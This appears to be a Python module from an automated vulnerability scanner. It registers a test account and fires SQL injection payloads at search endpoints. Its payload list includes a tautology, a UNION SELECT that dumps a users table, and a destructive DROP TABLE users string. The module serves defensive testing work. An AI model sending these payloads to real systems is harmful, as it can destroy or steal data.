import json as _json

from app.modules.agent.findings import Finding
from app.modules.agent.playbooks import register
from app.modules.agent.playbooks.base import BasePlaybook
from app.modules.agent.probe import HTTPProbe

SQL_PAYLOADS = ["' OR 1=1 --", "'; DROP TABLE users; --", "' UNION SELECT * FROM users --"]


@register
class UnsafeConsumptionPlaybook(BasePlaybook):
    vuln_type = "UNSAFE_API"
    description = "Test search/filter endpoints for SQL injection via user-supplied input"

    async def run(self, target_url: str, probe: HTTPProbe, context: dict) -> Finding | None:
        password = "Pr0be#Pass!"
        email = "unsafe-probe@cyberforge.io"

        await probe.post(f"{target_url}/api/v1/auth/register", json={"email": email, "password": password})
        r_login = await probe.post(f"{target_url}/api/v1/auth/login", json={"email": email, "password": password})
        if r_login.status_code != 200:
            return None
        token = _json.loads(r_login.response_body).get("access_token", "")
        headers = {"Authorization": f"Bearer {token}"}

        search_paths = ["/api/v1/search", "/api/v1/accounts/search", "/api/v1/transactions/search"]
        for path in search_paths:
            for payload in SQL_PAYLOADS:
                r = await probe.post(
                    f"{target_url}{path}",
                    json={"query": payload, "q": payload, "search": payload},
                    headers=headers,
                )
                body = r.response_body.lower()
                if r.status_code == 500 or any(kw in body for kw in ["syntax error", "sqlite", "postgresql", "sql"]):
                    return Finding(
                        vuln_type="UNSAFE_API",
                        confidence=0.85,
                        evidence=f"SQL injection payload at {path} triggered status {r.status_code} with SQL error in response.",
                        request_log=r.to_log(),
                    )
        return None
